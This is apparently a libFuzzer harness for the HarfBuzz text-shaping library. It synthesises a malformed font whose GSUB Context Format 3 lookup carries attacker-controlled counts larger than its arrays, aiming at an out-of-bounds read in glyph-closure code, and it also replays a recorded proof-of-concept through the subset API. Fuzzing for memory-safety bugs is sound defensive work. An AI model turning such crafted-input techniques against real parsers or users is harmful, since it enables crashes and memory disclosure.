#include "hb-fuzzer.hh"

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <assert.h>

#include "hb-subset.h"
#include "hb-ot.h"

#include <cstdint>
#include <cstddef>
#include <vector>

/* Helpers to emit big-endian fields into a byte vector. */
static void put16 (std::vector<uint8_t> &b, unsigned v) {
  b.push_back ((v >> 8) & 0xFF);
  b.push_back (v & 0xFF);
}
static void put32 (std::vector<uint8_t> &b, unsigned v) {
  b.push_back ((v >> 24) & 0xFF);
  b.push_back ((v >> 16) & 0xFF);
  b.push_back ((v >> 8) & 0xFF);
  b.push_back (v & 0xFF);
}

/*
 * Build a minimal sfnt carrying a GSUB table whose single lookup is a
 * Context Format 3 subtable with attacker-controlled glyphCount (inputCount)
 * and lookupCount headers that exceed the physical arrays actually present.
 *
 * Layout targets OT::context_closure_lookup / context_closure_recurse_lookups:
 * the recurse walk reads input[seqIndex-1] and lookupRecord[i] using these
 * on-disk counts without re-validating them against the mapped blob.
 */
static hb_blob_t *
build_gsub_face_blob (uint16_t glyphCount, uint16_t lookupCount,
                      const uint8_t *extra, size_t extra_len)
{
  /* ---- Build GSUB table body ---- */
  std::vector<uint8_t> gsub;

  /* GSUB header (version 1.0) */
  put16 (gsub, 1);           /* majorVersion */
  put16 (gsub, 0);           /* minorVersion */
  put16 (gsub, 10);          /* ScriptList offset */
  put16 (gsub, 0);           /* FeatureList offset (will fix) */
  put16 (gsub, 0);           /* LookupList offset (will fix) */

  /* --- ScriptList at offset 10 --- */
  size_t scriptListOff = gsub.size (); /* should be 10 */
  put16 (gsub, 1);           /* scriptCount */
  gsub.push_back ('D'); gsub.push_back ('F'); gsub.push_back ('L'); gsub.push_back ('T');
  put16 (gsub, 8);           /* Script offset (from ScriptList start) */
  /* Script table */
  put16 (gsub, 4);           /* DefaultLangSys offset */
  put16 (gsub, 0);           /* langSysCount */
  /* LangSys */
  put16 (gsub, 0);           /* lookupOrderOffset */
  put16 (gsub, 0);           /* requiredFeatureIndex */
  put16 (gsub, 1);           /* featureIndexCount */
  put16 (gsub, 0);           /* featureIndices[0] */

  /* --- FeatureList --- */
  size_t featureListOff = gsub.size ();
  put16 (gsub, 1);           /* featureCount */
  gsub.push_back ('t'); gsub.push_back ('e'); gsub.push_back ('s'); gsub.push_back ('t');
  put16 (gsub, 8);           /* Feature offset */
  /* Feature table */
  put16 (gsub, 0);           /* featureParams */
  put16 (gsub, 1);           /* lookupIndexCount */
  put16 (gsub, 0);           /* lookupListIndices[0] */

  /* --- LookupList --- */
  size_t lookupListOff = gsub.size ();
  put16 (gsub, 1);           /* lookupCount */
  put16 (gsub, 4);           /* Lookup[0] offset (from LookupList start) */
  /* Lookup table */
  put16 (gsub, 6);           /* lookupType = 6 (Chaining? no) -> use 5 Context */
  /* NOTE: we actually want Context substitution = type 5 */
  /* overwrite above: patch lookupType to 5 */
  gsub[gsub.size () - 2] = 0; gsub[gsub.size () - 1] = 5;
  put16 (gsub, 0);           /* lookupFlag */
  put16 (gsub, 1);           /* subTableCount */
  put16 (gsub, 8);           /* subtable[0] offset (from Lookup start) */

  /* --- ContextFormat3 subtable --- */
  /* Lookup start was at lookupListOff + 4; subtable at +8 from there */
  size_t subtableOff = gsub.size ();

  put16 (gsub, 3);                 /* format = 3 (coverage based) */
  put16 (gsub, glyphCount);        /* glyphCount  (== inputCount)  ATTACKER CONTROLLED */
  put16 (gsub, lookupCount);       /* lookupCount                 ATTACKER CONTROLLED */

  /* coverageOffsets[glyphCount]: we emit ONE real coverage offset only,
   * so if glyphCount > 1 the array is physically short -> count overrun. */
  size_t covArrayStart = gsub.size ();
  /* one coverage offset placeholder; patch later */
  put16 (gsub, 0);

  /* lookupRecords[lookupCount]: emit ONE real record only (4 bytes:
   * sequenceIndex, lookupListIndex). If lookupCount > 1 the array is short. */
  put16 (gsub, 0);                 /* sequenceIndex = 0 */
  put16 (gsub, 0);                 /* lookupListIndex = 0 (recurse to self) */

  /* append some attacker bytes right after, so count overruns read these
   * (controls what sequenceIndex/lookupListIndex the overrun sees). */
  for (size_t i = 0; i < extra_len && i < 64; i++)
    gsub.push_back (extra[i]);

  /* --- Coverage table (Format 2, one range) --- */
  size_t coverageOff = gsub.size ();
  /* patch coverageOffsets[0] to point here, relative to subtable start */
  unsigned covRel = (unsigned) (coverageOff - subtableOff);
  gsub[covArrayStart]     = (covRel >> 8) & 0xFF;
  gsub[covArrayStart + 1] = covRel & 0xFF;

  put16 (gsub, 2);           /* coverageFormat = 2 */
  put16 (gsub, 1);           /* rangeCount = 1 */
  put16 (gsub, 0);           /* range[0].first glyph */
  put16 (gsub, 2);           /* range[0].last glyph */
  put16 (gsub, 0);           /* range[0].startCoverageIndex */

  /* Fix FeatureList / LookupList offsets in header */
  gsub[6] = (featureListOff >> 8) & 0xFF; gsub[7] = featureListOff & 0xFF;
  gsub[8] = (lookupListOff >> 8) & 0xFF;  gsub[9] = lookupListOff & 0xFF;
  (void) scriptListOff;

  /* ---- Wrap GSUB in an sfnt with a minimal maxp/cmap so face is usable ---- */
  /* We provide: maxp (numGlyphs), GSUB. */
  std::vector<uint8_t> maxp;
  put32 (maxp, 0x00005000);  /* version 0.5 */
  put16 (maxp, 16);          /* numGlyphs */

  struct Tab { const char *tag; std::vector<uint8_t> *data; };
  std::vector<uint8_t> *gsubp = &gsub;
  std::vector<uint8_t> *maxpp = &maxp;
  Tab tabs[2] = {
    { "GSUB", gsubp },
    { "maxp", maxpp },
  };
  unsigned numTables = 2;

  std::vector<uint8_t> sfnt;
  put32 (sfnt, 0x00010000);  /* sfnt version */
  put16 (sfnt, numTables);
  /* searchRange / entrySelector / rangeShift (approximate, not validated strictly) */
  put16 (sfnt, 16);
  put16 (sfnt, 0);
  put16 (sfnt, numTables * 16 - 16);

  unsigned headerSize = 12 + numTables * 16;
  unsigned curOff = headerSize;

  /* table directory */
  unsigned offsets[2];
  unsigned lengths[2];
  for (unsigned i = 0; i < numTables; i++) {
    lengths[i] = (unsigned) tabs[i].data->size ();
    offsets[i] = curOff;
    for (int k = 0; k < 4; k++) sfnt.push_back ((uint8_t) tabs[i].tag[k]);
    put32 (sfnt, 0);             /* checksum (ignored) */
    put32 (sfnt, offsets[i]);
    put32 (sfnt, lengths[i]);
    unsigned padded = (lengths[i] + 3) & ~3u;
    curOff += padded;
  }

  /* table data, 4-byte padded */
  for (unsigned i = 0; i < numTables; i++) {
    sfnt.insert (sfnt.end (), tabs[i].data->begin (), tabs[i].data->end ());
    unsigned pad = ((lengths[i] + 3) & ~3u) - lengths[i];
    for (unsigned p = 0; p < pad; p++) sfnt.push_back (0);
  }

  return hb_blob_create ((const char *) sfnt.data (), (unsigned) sfnt.size (),
                         HB_MEMORY_MODE_READONLY,
                         /* make a copy so vector can be freed */
                         nullptr, nullptr)
             ? hb_blob_create ((const char *) sfnt.data (), (unsigned) sfnt.size (),
                               HB_MEMORY_MODE_DUPLICATE, nullptr, nullptr)
             : nullptr;
}

extern "C" int LLVMFuzzerTestOneInput (const uint8_t *data, size_t size)
{
  alloc_state = size; /* see src/failing-alloc.c */

  /* -------- Route A: the synthesised GSUB-Context container (H5 anchor) -------
   * Carve the controlling count fields explicitly so the fuzzer owns them.
   * These are the glyphCount (inputCount) and lookupCount headers that
   * context_closure_recurse_lookups trusts without bounds re-validation. */
  if (size >= 4)
  {
    uint16_t glyphCount  = (uint16_t) ((data[0] << 8) | data[1]);
    uint16_t lookupCount = (uint16_t) ((data[2] << 8) | data[3]);

    const uint8_t *extra = (size > 4) ? data + 4 : nullptr;
    size_t extra_len = (size > 4) ? size - 4 : 0;

    hb_blob_t *synth = build_gsub_face_blob (glyphCount, lookupCount,
                                             extra, extra_len);
    if (synth)
    {
      hb_face_t *face = hb_face_create (synth, 0);

      /* Drive the GSUB substitute closure directly through the public entry,
       * which walks every lookup's closure -> Context::closure ->
       * context_closure_lookup -> context_closure_recurse_lookups with the
       * attacker-controlled inputCount/lookupCount. This is a route the
       * subset-plan harnesses do not take with a hand-built count overrun. */
      hb_set_t *glyphs = hb_set_create ();
      hb_set_add (glyphs, 0);
      hb_set_add (glyphs, 1);
      hb_set_add (glyphs, 2);

      /* nullptr lookups -> iterate ALL lookups (reaches our Context lookup). */
      hb_ot_layout_lookups_substitute_closure (face, nullptr, glyphs);

      /* Also exercise the per-lookup entry (index 0 is our Context lookup). */
      hb_set_t *glyphs2 = hb_set_create ();
      hb_set_add (glyphs2, 0);
      hb_set_add (glyphs2, 1);
      hb_set_add (glyphs2, 2);
      hb_ot_layout_lookup_substitute_closure (face, 0, glyphs2);

      hb_set_destroy (glyphs2);
      hb_set_destroy (glyphs);
      hb_face_destroy (face);
      hb_blob_destroy (synth);
    }
  }

  /* -------- Route B: the recorded-PoC bytes through the subset path -----------
   * Keep the reference harness's bytes-to-API mapping intact so the seeded
   * PoC remains a valid input: feed (data,size) as the raw face blob, then
   * subset with layout tables retained. This drives _populate_gids_to_retain
   * -> _gsub_closure_glyphs_lookups_features -> the same closure region, so a
   * fixed build still exercises the path end-to-end from the original PoC. */
  {
    hb_blob_t *blob = hb_blob_create ((const char *) data, (unsigned) size,
                                      HB_MEMORY_MODE_READONLY, nullptr, nullptr);
    hb_face_t *face = hb_face_create (blob, 0);

    hb_subset_input_t *input = hb_subset_input_create_or_fail ();
    if (input)
    {
      /* Retain layout tables so GSUB closure runs. */
      hb_set_del (hb_subset_input_drop_tables_set (input), HB_TAG ('G', 'S', 'U', 'B'));
      hb_set_del (hb_subset_input_drop_tables_set (input), HB_TAG ('G', 'P', 'O', 'S'));
      hb_set_del (hb_subset_input_drop_tables_set (input), HB_TAG ('G', 'D', 'E', 'F'));

      hb_set_t *codepoints = hb_subset_input_unicode_set (input);
      hb_set_add (codepoints, 'A');
      hb_set_add (codepoints, 'B');
      hb_set_add (codepoints, 'C');

      hb_face_t *result = hb_subset (face, input);
      hb_face_destroy (result);
      hb_subset_input_destroy (input);
    }

    hb_face_destroy (face);
    hb_blob_destroy (blob);
  }

  return 0;
}